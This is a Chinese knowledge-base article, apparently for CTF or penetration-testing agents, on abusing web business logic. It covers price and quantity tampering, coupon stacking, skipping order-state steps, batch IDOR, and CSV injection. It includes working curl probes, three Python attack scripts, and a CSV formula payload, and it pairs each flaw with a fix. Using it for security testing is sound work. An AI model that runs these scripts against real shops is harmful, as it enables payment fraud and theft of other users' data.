---
title: Web 业务逻辑漏洞滥用
categories: ["web"]
topics: ["金额与数量篡改", "订单状态机跳步", "优惠券叠加", "批量接口越权", "业务逻辑判读"]
signals: ["price 参数", "quantity", "coupon", "order/complete", "ids[]", "balance"]
load_when: 目标存在下单/支付/优惠券/积分/审批/批量接口，且请求体里出现金额、数量、状态或资源 id 等可被客户端影响的业务字段时，加载本文做少量请求的业务逻辑判读。
---

# Web 业务逻辑滥用

> **适用版本**：任意电商/票务/订阅/积分/SaaS 计费类业务，不限框架；PHP/Java/Node 的 `req.body` 直传 ORM、前端计算 total、状态存隐藏域的实现最易命中
> **最后更新**：2026-12-06
> **覆盖**：金额与数量面（负数/0/小数/溢出/客户端传价）、优惠券叠加与互斥绕过、订单状态机跳步与重放、批量接口混入他人资源、令牌里的余额、CSV 注入、少量请求确认法
> **边界**：越权本身（IDOR/mass assignment）见 `knowledge/web-idor-mass-assignment.md`，并发与单包竞态见 `knowledge/web-race-cache-host.md`、`knowledge/web-single-packet-race.md`，限流绕过见 `knowledge/web-api-rate-limit-bypass.md`，本文只讲业务规则本身的失效
> **参考**：见文末「参考来源」

## 识别与 Triage

**第一信号**：请求体里出现**本该由服务端算出来的值**——`price`、`total`、`amount`、`discount`、`shipping_fee`、`points`、`balance`、`status`、`role`、`is_paid`、`verify_state`；或者接口名字带动词（`/order/complete`、`/pay/callback`、`/coupon/apply`、`/refund`、`/approve`）。

**少量请求判读（3 请求法，不做无脑 fuzz）**：

```bash
# 请求 1：正常单（基线）—— 记录服务端回显的金额、订单号、状态
curl -s -X POST http://TARGET/api/order -H 'Content-Type: application/json' \
  -d '{"sku":1001,"quantity":1,"coupon":"SAVE10"}' | tee /tmp/order_ok.json

# 请求 2：只改一个业务字段（这里把价格塞进去），其余不动
curl -s -X POST http://TARGET/api/order -H 'Content-Type: application/json' \
  -d '{"sku":1001,"quantity":1,"price":0.01,"coupon":"SAVE10"}' | tee /tmp/order_cheap.json

# 请求 3：对比两次回显的 total / subtotal / 订单状态 —— 变小即服务端采纳了客户端 price
python3 - <<'PY'
import json
a=json.load(open('/tmp/order_ok.json')); b=json.load(open('/tmp/order_cheap.json'))
for k in ("total","price","amount","status","coupon_discount"):
    if k in a or k in b: print(k, "基线=", a.get(k), "篡改后=", b.get(k))
PY

# 找隐藏的业务字段：把「创建订单」的响应完整存下来，看有没有 status/paid/role
curl -s http://TARGET/api/order/12345 | python3 -m json.tool | grep -iE 'status|paid|state|role|amount|refund'

# 枚举动作端点（对每个只发一次，正常参数，看是否 200 + 业务成功）
for p in order/complete order/pay order/confirm refund cancel approve ship; do
  printf "%-16s " "$p"; curl -s -o /dev/null -w "%{http_code}\n" -X POST "http://TARGET/api/$p" -d 'id=12345'
done
```

| 现象 | 推断 |
| --- | --- |
| 传 `price` 后 `total` 跟着变 | 服务端信任客户端价，直接篡改 |
| 传 `price` 后 `total` 不变但 200 | 字段被忽略；转 `quantity`/`coupon`/`sku` 维度 |
| `quantity=-1` 返回 200 且总额为负 | 负数项，配合退款/换货能把余额做正 |
| `quantity=0` 下单成功但没扣库存 | 0 元占位单，可再走支付幂等/发货逻辑 |
| `quantity=2147483648` 成功且金额为负 | int32 溢出 |
| `POST /order/complete` 未支付订单直接变已完成 | 状态机缺前置校验 |
| `/api/order/1` 换个 id 能读他人订单 | 越权（转 `knowledge/web-idor-mass-assignment.md`） |
| 同一张券连用两次都成功 | 券的核销非原子/无唯一约束 |
| 退款后订单里的商品仍可下载/发货 | 退款未回收权益，可无限刷 |

## 核心知识点

### 金额与数量：服务端在信任什么

业务逻辑漏洞的定义就是「代码按开发者写的跑，但规则不是业务想要的」。金额面有五个独立的失效点，彼此可以叠加：

1. **客户端传价**：`price`/`total`/`discount` 被服务端采纳，回显金额随之变化——最常见，3 请求法一次定性。
2. **符号与零**：`quantity=-1` 让行项目小计为负，把总额拉低甚至为负；`quantity=0` 生成 0 元单。很多实现只做类型校验不做范围校验（CWE-1284）。
3. **小数与精度**：金额用 `float` 存，`0.001` 元在 `round(x*100)/100` 后变 0，配合「取整算总额、不取整算退款」可套利；`intval("1e-9")` 得 0、`intval("1e9")` 得 1（PHP 语义，需实测）。
4. **整数溢出**：`2147483648` 在 int32 列上回绕成负；Java `int`、MySQL `INT`、C# `int` 都可能命中。
5. **货币与单位混淆**：改 `currency` 不改 `amount`（USD 100 → JPY 100）；或 `amount` 在支付接口是「分」、在退款接口是「元」。

**判读信号**：请求里有金额字段；响应里回显金额；订单列表能看到 `total` 与明细不一致。
**验证方法**：3 请求法（基线 → 只改一个字段 → diff 回显），每次只改一个变量；负数/0/小数/大数/科学计数各来一发，共 5 发。
**常见修复**：只接收 `sku` + `quantity`，价格、税费、运费全部服务端查表重算；金额用最小货币单位的整数（分）存储；`quantity` 做 `[1, stock]` 范围校验；金额合计用 decimal 而非 float。

### 优惠券：叠加、互斥与回收

券的缺陷集中在「三处状态不同步」：券的可用性校验、券的核销标记、订单的总价计算。

- **叠加**：两张互斥券本应二选一，但接口允许分两次 `POST /coupon/apply`，每次只校验券自身有效、不校验与已用券互斥 → 两个 50% off 叠成 75% off，超过 100% 时总额为负（平台倒贴）。
- **互斥绕过**：互斥规则常只写在前端（选了 A 就禁用 B）；直接用 API 提交两张即可。变体是同一张券用不同大小写 `SAVE10` vs `save10` 被当成两张。
- **重复核销**：券的核销是「先查未使用，再 UPDATE 为已使用」，两步之间没有事务/唯一约束 → 顺序重放两次即可用多次（并发细节见 `knowledge/web-race-cache-host.md`、`knowledge/web-single-packet-race.md`）。
- **退款不回收 / 越权用券**：下单用券 → 退款 → 券未退回（或退回了但优惠仍生效）；或 `coupon_id` 属于别人而服务端只查券有效性不查归属（本质是 IDOR）。

**判读信号**：`coupon`/`coupon_id`/`promo`/`voucher` 字段；响应里有 `discount` 与 `total` 两个数；券列表接口返回 `status`。
**验证方法**：同一单依次 apply 两张券，看 `discount` 是否累加；对同一张券连发两次，看是否都成功；下单→退款→再下单，看券是否回来了。
**常见修复**：券的互斥与叠加规则在服务端「一次性」计算（一个 `apply_coupons(order, ids)` 事务），核销用唯一约束 `(user_id, coupon_id, order_id)`，退款走补偿事务且状态机只允许「未使用→已锁→已使用→已退款」单向流转。

### 订单状态机：跳步与重放

多步流程（下单 → 支付 → 发货 → 收货 → 退款）如果没有显式状态机，只靠「前端按顺序调接口」，那每个端点都是独立的攻击面：

- **跳步**：直接 `POST /order/complete`、`/order/ship`、`/order/confirm`，服务端只校验「订单存在且属于你」，不校验「当前状态是否为待完成」→ 未支付订单变已完成，或未发货直接确认收货并触发分账。
- **重放**：支付回调 `/pay/callback` 无签名或无幂等键 → 同一笔回调重放 N 次，余额/积分加 N 次；或「领取新人礼」在完成态仍可再次触发。
- **状态可控**：`PATCH /order/1 {"status":"paid"}` 若能直接把状态写成 `paid`，支付环节被完全绕过（这是 mass assignment 与业务逻辑的交叉，见 `knowledge/web-idor-mass-assignment.md`）。
- **终态可逆**：`cancelled` 的订单还能 `pay`；`refunded` 的订单还能 `ship`——缺少「终态不可逆」约束。

**判读信号**：接口按动词分路由且没有统一的状态校验；响应里的 `status` 是字符串枚举；存在回调类端点。
**验证方法**：拿一个**未支付**订单，对每个动作端点各发一次（上面 Triage 的循环），成功即漏洞；再看 `status` 是否被写入。
**常见修复**：状态机放服务端并有 `allowed_transitions` 白名单，每个动作先 `SELECT ... FOR UPDATE` 校验当前状态再更新；回调必须验签 + 幂等键 + 落库唯一约束。

### 越权链：`user_id`、`self` 与隐藏字段

一句话原则：**身份只能来自服务端 session/token，不能来自请求体**。实战里三种混用最容易漏：

- `/api/user/1/order` 与 `/api/user/self/order` 并存——`self` 分支做了归属校验，数字 id 分支忘了。
- `user_id` 在 body 里可传，服务端「有则用、无则取 session」，于是可以替他人下单/查单。
- 隐藏字段 `role`/`is_admin`/`tenant_id` 被 mass assignment 直接写库。

批量接口再叠一层：`ids[]=1&ids[]=2` 里混入他人资源，服务端只校验「第一个」或「全部存在」就返回，造成批量读取/批量删除。机制见 `knowledge/web-idor-mass-assignment.md`，本文只把它当提权跳板。

### 令牌里的余额与权益

`JWT` claim 里放 `balance`/`credits`/`plan`/`role`，且服务端**信任 claim 而不查库**——改不了签名也能靠「换 token 来源」打：注册时 `plan` 由客户端传、老版本 token 不失效、`alg=none`（引用 `knowledge/web-jwt-advanced.md`）。同理 cookie 里明文 `credit=100`、`localStorage` 里存「已付费」标记。

判读信号：token 解出来是人可读的 JSON（`base64url` 中间段）；响应里 `balance` 与「服务端扣费后的值」不同步。

### 少量请求确认法（不要无脑 fuzz）

业务逻辑的确认成本应该极低，因为每个「异常成功」本身就是证据。固定套路：

1. **建模**：先把业务画成「字段表 + 状态机」——哪些字段是服务端该算的，状态有哪些合法迁移。
2. **单变量差分**：对每个可疑字段只改一次，看回显。改一个字段没反应就换下一个，不重复试。
3. **找前端看不见的入口**：`OPTIONS`/`GET /api` 拿路由表，或从 JS bundle 里 grep `/api/`，往往能找到 UI 不给的 `complete`/`refund`/`admin` 端点。
4. **终态验证**：漏洞的判据是「影响可见」——账户余额变了、他人数据出来了、商品到手了，而不是「接口返回 200」。
5. **收敛**：一旦确认，用最小复现（1–3 个请求）写报告/拿 flag，不要为了「证明严重性」去放大金额或刷大量数据。

## 攻击链与解题流程

### Step 1 建模：字段表 + 状态机
**目的**：知道哪些值该由服务端算、状态该怎么走，避免盲试。
**命令**：抓完整业务流程（注册→下单→支付→发货）的每个请求，落成一张表：
```bash
# 用 mitmproxy 录一遍正常流程，导出成可重放的请求清单
mitmdump -w /tmp/flow.mitm --set flow_detail=0 &
# 结束后用 curl 复现：
mitmdump -nr /tmp/flow.mitm --set flow_detail=3 2>/dev/null | grep -E '^(GET|POST|PUT|PATCH)'
```
**失败分支**：拿不到完整流程（需要真实支付）→ 只保留「下单前」的接口，用 mock 数据把状态机后半段当作黑盒逐个端点探测。

### Step 2 金额面单变量差分
**目的**：确认服务端是否信任客户端金额/数量。
**命令**：跑「模板 1」的数值矩阵（同一 sku 只改一个字段，12 发），记录 `total` 与 `status`。
**失败分支**：全部被拒（400）→ 说明有基础校验，转 Step 3；全部 200 但金额不变 → 金额字段被忽略，改试 `coupon`/`sku`/`currency`。

### Step 3 状态机跳步
**目的**：找到没有前置校验的终态动作。
**命令**：生成一个**未支付**订单，然后对 Triage 里枚举出的动作端点各发一次（带正确 id 与鉴权），记录哪些返回业务成功。
**失败分支**：全部 403/409 → 状态机较严；改试「重放」（同一 `complete` 发两次）与「顺序颠倒」（先 `confirm` 再 `ship`）。

### Step 4 券与积分的组合面
**目的**：找到叠加/互斥/回收缺陷。
**命令**：`POST /coupon/apply` 两次（不同券、同一券各来一轮）；下单→退款→查券状态。
**失败分支**：第二次 apply 返回 409 且 `discount` 不累加 → 互斥在服务端生效；改试「大小写/空格/换接口版本」绕过，或转「退款不回收」。

### Step 5 越权与批量混入
**目的**：确认能否替他人操作或批量拿数据。
**命令**：跑「模板 3」；或手工把 `user_id`/`ids[]` 换成第二账号的资源 id，比较响应条数与内容。
**失败分支**：返回 403 或只返回自己的资源 → 归属校验健全；转隐藏字段（`role`/`tenant_id`）与 GraphQL 全局 id。

### Step 6 终态确认与收敛
**目的**：拿到「钱/物/数据」层面的证据，且可复现。
**命令**：重跑最小步骤，记录前后两次的 `balance`/`stock`/`order.status`；导出为 3 条以内的请求序列。
**失败分支**：影响只在并发下出现（单发无效）→ 转 `knowledge/web-single-packet-race.md` 的单包竞态手法，不要在这里硬刷。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| 客户端传价 | 服务端 `total` 取 body | 最直接；3 请求法一次定性 |
| 负数数量 | 只校验 `is_int` | 行项目小计为负，总额被拉低 |
| 零元单 | 允许 `quantity=0` | 生成 0 元单后走发货/开票拿实物 |
| 币种/单位混淆 | `currency` 与 `amount` 分离 | USD→JPY 不改数值；分/元互换 |
| 券叠加 | 互斥只在 UI | 两次 apply 依次提交，折扣累加超 100% |
| 券重复核销 | 查改非原子 | 顺序重放两次即可；并发更快 |
| 状态跳步 | 动作端点无前置校验 | 直接打 `/order/complete`、`/ship` |
| 回调重放 | 无验签/无幂等键 | 同一支付回调重放 N 次，余额加 N 次 |
| 退款不回收 | 权益与订单解耦 | 退款后仍可下载/发货/继续用会员 |
| 批量 ids 混入 | 只校验首个 id | `ids[]` 里混 1 个他人资源就能批量外带 |
| CSV 注入 | 导出报表拼接字段 | 昵称写 `=cmd\|' /C calc'!A1`，运营打开即触发 |

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 版本/备注 |
| --- | --- | --- |
| requests | 打点与差分 | 2.31+，`proxies=` 走 Burp |
| jq / python -m json.tool | 对比回显 | JSON 格式化后 diff 更直观 |
| ffuf | 枚举动作端点 | 2.x，`-X POST -w` |
| mitmproxy / Burp | 录流程、重放 | `mitmdump -w`；Burp Repeater 做单变量差分 |
| argon/turbo-intruder | 并发核销（竞态） | 只用 1–2 次验证，细节见竞态文 |
| prettier/js-beautify | 读 JS bundle 找隐藏端点 | 见 `knowledge/web-frontend-js-crypto-reverse.md` |

### 模板 1：金额面数值矩阵

```python
#!/usr/bin/env python3
"""price_probe.py —— 金额/数量面的单变量差分
用法: python3 price_probe.py http://TARGET/api/order <token> [sku]
"""
import sys, json, requests

url, token = sys.argv[1], sys.argv[2]
sku = sys.argv[3] if len(sys.argv) > 3 else "1001"
H = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}
CASES = [
    ("基线",        {"quantity": 1}),
    ("零数量",      {"quantity": 0}),
    ("负数",        {"quantity": -1}),
    ("小数",        {"quantity": 0.5}),
    ("科学计数",    {"quantity": "1e-9"}),
    ("大数",        {"quantity": 2147483648}),
    ("字符串数字",  {"quantity": "1"}),
    ("重复参数",    {"quantity": [1, 1]}),
    ("客户端价格",  {"quantity": 1, "price": 0.01}),
    ("币种切换",    {"quantity": 1, "currency": "JPY"}),
]

base_total = None
for name, extra in CASES:
    body = {"sku": sku, **extra}
    try:
        r = requests.post(url, json=body, headers=H, timeout=10)
    except Exception as e:
        print(f"{name:<10} EXC {e}"); continue
    try:
        d = r.json()
    except Exception:
        d = {}
    total = d.get("total", d.get("amount", d.get("price")))
    if name == "基线":
        base_total = total
    flag = ""
    if total is not None and base_total is not None and total < base_total:
        flag = "  <== 金额下降！服务端信任了客户端字段"
    print(f"{name:<10} {r.status_code} total={total} status={d.get('status')}{flag}")
```

### 模板 2：状态机跳步探测

```python
#!/usr/bin/env python3
"""fsm_probe.py —— 对未支付订单盲打所有动作端点
用法: python3 fsm_probe.py <base_url> <token> <order_id>
"""
import sys, requests

base, token, oid = sys.argv[1].rstrip("/"), sys.argv[2], sys.argv[3]
H = {"Authorization": f"Bearer {token}"}
ACTIONS = ["complete", "pay", "confirm", "ship", "deliver", "finish",
           "approve", "verify", "refund", "cancel", "close"]

def state():
    try:
        return requests.get(f"{base}/api/order/{oid}", headers=H, timeout=8).json().get("status")
    except Exception:
        return "?"

print("初始状态:", state())
for a in ACTIONS:
    try:
        r = requests.post(f"{base}/api/order/{a}", json={"id": oid}, headers=H, timeout=8)
    except Exception:
        continue
    if r.status_code < 400 and "error" not in r.text.lower()[:80]:
        print(f"[+] POST /order/{a} -> {r.status_code} {r.text[:150]} | 状态变为 {state()}")

# 顺手试一次「状态直写」（mass assignment 交叉点）
r = requests.patch(f"{base}/api/order/{oid}", json={"status": "paid"}, headers=H, timeout=8)
print("PATCH status=paid ->", r.status_code, state())
```

### 模板 3：批量接口 ids 混入

```python
#!/usr/bin/env python3
"""batch_idor.py —— 在合法 ids 里混入他人资源，看是否被一起返回
用法: python3 batch_idor.py <url> <token> <own_id> <victim_id>
"""
import sys, requests

url, token, own, victim = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
H = {"Authorization": f"Bearer {token}"}

def ask(ids):
    variants = [
        {"ids": ids}, {"ids[]": ids}, {"id": ids},
    ]
    out = []
    for body in variants:
        r = requests.post(url, json=body, headers=H, timeout=10)
        out.append((list(body)[0], r.status_code, len(r.text), victim in r.text))
    return out

for ids in ([own], [own, victim], [victim, own], [victim]):
    for form, code, size, leaked in ask(ids):
        print(f"ids={ids} form={form:<6} {code} size={size} 泄露他人={leaked}")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 200 当成功 | 接口返回 200 但 `total`/`status` 未变 | 只看**回显的业务值**与后续 GET 的终态，不看状态码 |
| 一次改多个字段 | 无法归因哪个字段生效 | 严格单变量差分，每次只改一处 |
| 无脑 fuzz 业务参数 | 几百个请求全 200，判据为 0 | 先建模再打；每个字段 1 发，异常再深挖 |
| 金额不变就放弃 | 漏掉「数量/券/币种」维度 | 换维度而不是换工具；券与数量常一起生效 |
| 忘记服务端取整 | 小数被静默取整，看不出差异 | 用 0.001/0.004 探临界，比 0.5 有效 |
| 只在单发下测竞态 | 券只核销一次，误判安全 | 并发用 2 个请求验证（见竞态文），不刷量 |
| 退款路径不测 | 只测下单，漏掉权益回收 | 下单→退款→再检查权益/券/库存 |
| 拿不到真实支付 | 状态机后半段无法验证 | 用「未支付订单 + 直接打终态端点」绕过支付步骤 |
| 把越权当业务逻辑 | 结论写错类别 | 归属校验缺失归 IDOR；规则缺失归业务逻辑，报告分开写 |

## 进阶方向

- **把业务规则写成不变量再逐条打**：把「余额不为负」「券只能用一次」「终态不可逆」写成断言，每条给一个 1 请求的违反尝试——比枚举 payload 更系统，也更容易写进报告。
- **状态机自动化**：从 JS bundle/OpenAPI 里提取所有动作端点，构建「端点 × 当前状态」矩阵自动打一轮，产出一张「哪些迁移未被校验」的表。
- **金额套利组合搜索**：单点缺陷收益小，组合（负数量 + 券叠加 + 币种切换）常能一次把总额做到负数；用脚本枚举组合而非人工试。
- **可观测性反查**：审计时看「同券多核销」「短时间大量 0 元单」是否有告警规则——该 OWASP 清单明确要求 per-feature 限流与价值发放审计。
- **与并发/幂等合流**：所有「先查后写」的业务点（核销、领取、库存扣减）都应视为竞态候选，单发正常不代表安全；把 Step 6 的「并发才出现」结论当作主线继续。

## 参考来源

1. OWASP Cheat Sheet：Business Logic Security（服务端重算、状态机、幂等键、滥用防护清单） — https://cheatsheetseries.owasp.org/cheatsheets/Business_Logic_Security_Cheat_Sheet.html（访问于 2026-12-06）
2. OWASP WSTG：Business Logic Testing（10.x 业务逻辑测试项，含支付功能与库存耗尽） — https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/10-Business_Logic_Testing/（访问于 2026-12-06）
3. CWE-840：Business Logic Errors — https://cwe.mitre.org/data/definitions/840.html（访问于 2026-12-06）
4. CWE-841：Improper Enforcement of Behavioral Workflow — https://cwe.mitre.org/data/definitions/841.html（访问于 2026-12-06）
5. CWE-367：Time-of-check Time-of-use (TOCTOU) Race Condition — https://cwe.mitre.org/data/definitions/367.html（访问于 2026-12-06）
6. CWE-1284：Improper Validation of Specified Quantity in Input — https://cwe.mitre.org/data/definitions/1284.html（访问于 2026-12-06）
7. CWE-190：Integer Overflow or Wraparound — https://cwe.mitre.org/data/definitions/190.html（访问于 2026-12-06）
8. Stripe API：Idempotent requests（幂等键参数绑定与保留窗口） — https://docs.stripe.com/api/idempotent_requests（访问于 2026-12-06）
